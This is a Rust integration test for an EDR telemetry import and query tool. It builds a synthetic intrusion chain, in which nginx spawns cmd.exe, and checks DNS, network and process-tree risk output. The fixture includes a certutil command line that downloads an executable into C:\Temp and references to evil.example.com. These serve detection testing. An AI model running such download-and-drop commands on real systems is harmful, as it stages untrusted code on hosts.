//! EDR 导入链路集成测试：合成多键 JSON → json2sqlite → 表浏览 / DNS / 网络连接 / 进程链
//!
//! 夹具按**真实 datasrvnew.db 键空间**构造（S7）：
//! - processes.hash 是进程键；p_path_hash → files.hash（进程镜像文件）；cmd_hash → cmds.hash；
//! - files.hash / cmds.hash 各自独立（与 processes.hash 不同空间，混用即 JOIN 恒空）；
//! - 父子关系只来自 processes_create(des_hash=子, src_hash=父)。

use tracelens_lib::services::edr::{import, query};

const H1: &str = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"; // processes.hash：nginx.exe（根）
const H2: &str = "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb"; // processes.hash：cmd.exe（nginx 拉起 → 高危）
const H3: &str = "cccccccccccccccccccccccccccccccc"; // processes.hash：Temp 落地 x.exe（高危）
const F1: &str = "f1111111111111111111111111111111"; // files.hash：nginx 镜像
const F2: &str = "f2222222222222222222222222222222"; // files.hash：cmd 镜像
const F3: &str = "f3333333333333333333333333333333"; // files.hash：x.exe 镜像
const C1: &str = "e1111111111111111111111111111111"; // cmds.hash：cmd.exe 命令行
const C2: &str = "e2222222222222222222222222222222"; // cmds.hash：x.exe 命令行

fn sample_json() -> String {
    format!(
        r#"{{
  "processes": [
    {{"hash": "{H1}", "pid": 100, "p_path_hash": "{F1}", "cmd_hash": "", "proc_time": "2026-10-13 10:00:00"}},
    {{"hash": "{H2}", "pid": 200, "p_path_hash": "{F2}", "cmd_hash": "{C1}", "proc_time": "2026-10-13 10:01:00"}},
    {{"hash": "{H3}", "pid": 300, "p_path_hash": "{F3}", "cmd_hash": "{C2}", "proc_time": "2026-10-13 10:02:00"}}
  ],
  "cmds": [
    {{"hash": "{C1}", "cmd_line": "cmd.exe /c certutil -urlcache -f http://x/e.exe C:\\Temp\\x.exe"}},
    {{"hash": "{C2}", "cmd_line": "\"C:\\Temp\\x.exe\" --install"}}
  ],
  "files": [
    {{"hash": "{F1}", "file": "C:\\nginx\\nginx.exe", "file_name": "nginx.exe"}},
    {{"hash": "{F2}", "file": "C:\\Windows\\System32\\cmd.exe", "file_name": "cmd.exe"}},
    {{"hash": "{F3}", "file": "C:\\Temp\\x.exe", "file_name": "x.exe"}}
  ],
  "processes_create": [
    {{"des_hash": "{H2}", "src_hash": "{H1}", "c_time": "2026-10-13 10:01:00"}},
    {{"des_hash": "{H3}", "src_hash": "{H2}", "c_time": "2026-10-13 10:02:00"}}
  ],
  "dns_operator": [{{"src_hash": "{H2}", "name": "evil.example.com", "results": "1.2.3.4", "c_time": "2026-10-13 10:01:05"}}],
  "net_connect_operator": [{{"src_hash": "{H3}", "dst_ip": "1.2.3.4", "dst_port": "443", "src_ip": "10.0.0.5", "src_port": "50000", "c_time": "2026-10-13 10:02:05"}}],
  "weird_export": [{{"主机名": "web01", "风险": "高"}}]
}}"#
    )
}

#[test]
fn edr_pipeline() {
    let tmp = std::env::temp_dir().join(format!("tracelens_edr_test_{}.json", std::process::id()));
    let _guard_tmp = tracelens_core::testutil::TempRoot::adopt(tmp.clone());
    std::fs::write(&tmp, sample_json()).unwrap();

    let summary = import::process(tmp.to_str().unwrap(), |_, _, _| {}).expect("导入失败");
    // 3 进程 + 2 命令行 + 3 文件 + 2 进程创建边 + DNS + 网络 + 通用表（1）
    assert_eq!(summary["totalRows"], 13);
    let batch_dir = import::edr_dir().join(summary["id"].as_str().unwrap());

    let conn = query::open_readonly(&batch_dir).unwrap();

    // 表清单：6 个已知表（含行为表族回退名）+ 2 个通用回退表
    let tables = query::tables(&conn).unwrap();
    let names: Vec<&str> = tables.iter().map(|t| t["table"].as_str().unwrap()).collect();
    for expect in [
        "processes",
        "cmds",
        "files",
        "dns_operator",
        "net_connect_operator",
        "gen_processes_create",
        "gen_weird_export",
    ] {
        assert!(names.contains(&expect), "缺少表 {expect}，实际 {names:?}");
    }

    // 通用分页 + 模糊（未知表中文键被清洗为列）
    let we = query::get_log(&conn, "gen_weird_export", 1, 10, "").unwrap();
    assert_eq!(we["total"], 1);
    assert_eq!(we["columns"].as_array().unwrap().len(), 2);
    let hit = query::get_log(&conn, "gen_weird_export", 1, 10, "web01").unwrap();
    assert_eq!(hit["total"], 1);

    // 派生 DNS：h2 → processes.p_path_hash → files（路径）+ processes.cmd_hash → cmds（命令行）
    let dns = query::dns_records(&conn, 1, 10, "").unwrap();
    assert_eq!(dns["total"], 1);
    let d = &dns["data"][0];
    assert_eq!(d["domain"], "evil.example.com");
    assert_eq!(d["procPath"], "C:\\Windows\\System32\\cmd.exe", "h2 的 p_path_hash 应 join 出进程路径：{d}");
    assert_eq!(d["procName"], "cmd.exe");
    assert!(d["cmdLine"].as_str().unwrap().contains("certutil"), "h2 的 cmd_hash 应 join 出命令行：{d}");
    assert_eq!(query::dns_records(&conn, 1, 10, "evil.example").unwrap()["total"], 1, "域名过滤");
    assert_eq!(query::dns_records(&conn, 1, 10, "1.2.3.4").unwrap()["total"], 1, "解析结果过滤");
    assert_eq!(query::dns_records(&conn, 1, 10, "cmd.exe").unwrap()["total"], 1, "路径过滤走 p_path_hash→files");
    assert_eq!(query::dns_records(&conn, 1, 10, "certutil").unwrap()["total"], 1, "命令行过滤走 cmd_hash→cmds");
    assert_eq!(query::dns_records(&conn, 1, 10, "not-there").unwrap()["total"], 0);

    // 派生网络连接：h3 → 1.2.3.4:443，进程路径来自 files（不是 nginx 的 H1/F1 行）
    let net = query::net_connections(&conn, 1, 10, "").unwrap();
    assert_eq!(net["total"], 1);
    assert_eq!(net["data"][0]["dst"], "1.2.3.4:443");
    assert_eq!(net["data"][0]["procPath"], "C:\\Temp\\x.exe", "{:?}", net["data"][0]);
    assert!(net["data"][0]["cmdLine"].as_str().unwrap().contains("x.exe"));
    assert_eq!(query::net_connections(&conn, 1, 10, "1.2.3.4").unwrap()["total"], 1, "目标 IP 过滤");
    assert_eq!(query::net_connections(&conn, 1, 10, "not-there").unwrap()["total"], 0);

    // 进程链：3 节点 1 根（父子边只来自 processes_create；p_path_hash 指向 files，
    // 若误当父指针则 roots 必为 3），nginx→cmd（高危：中间件拉起命令执行）、Temp 落地（高危）
    let tree = query::process_tree(&conn).unwrap();
    assert_eq!(tree["total"], 3);
    assert_eq!(tree["roots"], 1, "父子边应来自 processes_create(des_hash,src_hash)：{tree}");
    assert_eq!(tree["risky"], 2, "中间件拉起命令执行 + Temp 落地各 1：{tree}");
    let nodes = tree["nodes"].as_array().unwrap();
    let label_of = |n: &serde_json::Value| n["label"].as_str().unwrap_or("").to_string();
    // 标签来自 files.file（hashes 无路径形态：取不到就会是 hash 前 12 位）
    assert!(
        nodes.iter().all(|n| label_of(n).contains(":\\")),
        "label 应经 processes.p_path_hash→files.file 取真实路径：{nodes:?}"
    );
    let root = nodes.iter().find(|n| label_of(n).contains("nginx.exe")).expect("nginx 节点应存在");
    assert_eq!(root["depth"], 0, "nginx 为根：{root}");
    assert_eq!(root["risk"], 0, "中间件进程本身不算风险：{root}");
    let cmd = nodes.iter().find(|n| label_of(n).contains("cmd.exe")).expect("cmd.exe 节点应存在");
    assert_eq!(cmd["depth"], 1, "cmd.exe 挂在 nginx 下：{cmd}");
    assert_eq!(cmd["risk"], 2, "中间件进程拉起命令执行程序应为高危：{cmd}");
    // 注意：不能用 contains("x.exe")——nginx.exe 也以 "x.exe" 结尾
    let landed = nodes.iter().find(|n| label_of(n).contains("C:\\Temp\\x.exe")).expect("x.exe 节点应存在");
    assert_eq!(landed["depth"], 2, "x.exe 挂在 cmd.exe 下：{landed}");
    assert_eq!(landed["risk"], 2, "Temp 落地应为高危：{landed}");

    drop(conn);
    std::fs::remove_dir_all(&batch_dir).unwrap();
    std::fs::remove_file(&tmp).unwrap();
}

/// S7 兼容性：无 processes_create 表（老批次/仅六表导出的采集包）→ 全部孤根，不得报错。
#[test]
fn edr_process_tree_without_processes_create_degrades_to_orphans() {
    let conn = rusqlite::Connection::open_in_memory().unwrap();
    conn.execute_batch(
        r"CREATE TABLE processes (hash TEXT, pid TEXT, p_path_hash TEXT, cmd_hash TEXT, proc_time TEXT);
         CREATE TABLE files (hash TEXT, file TEXT, file_name TEXT);
         CREATE TABLE cmds (hash TEXT, cmd_line TEXT);
         INSERT INTO files VALUES ('f1', 'C:\nginx\nginx.exe', 'nginx.exe');
         INSERT INTO processes VALUES ('a', '1', 'f1', '', ''), ('b', '2', '', '', '');",
    )
    .unwrap();
    let tree = query::process_tree(&conn).unwrap();
    assert_eq!(tree["total"], 2);
    assert_eq!(tree["roots"], 2, "缺 processes_create 时退化为全部孤根：{tree}");
    let nodes = tree["nodes"].as_array().unwrap();
    assert!(nodes.iter().any(|n| n["label"] == "C:\\nginx\\nginx.exe"), "files 标签仍可用：{nodes:?}");
    assert!(nodes.iter().any(|n| n["label"] == "b"), "无路径无命令行时回退 hash 前 12 位：{nodes:?}");
}
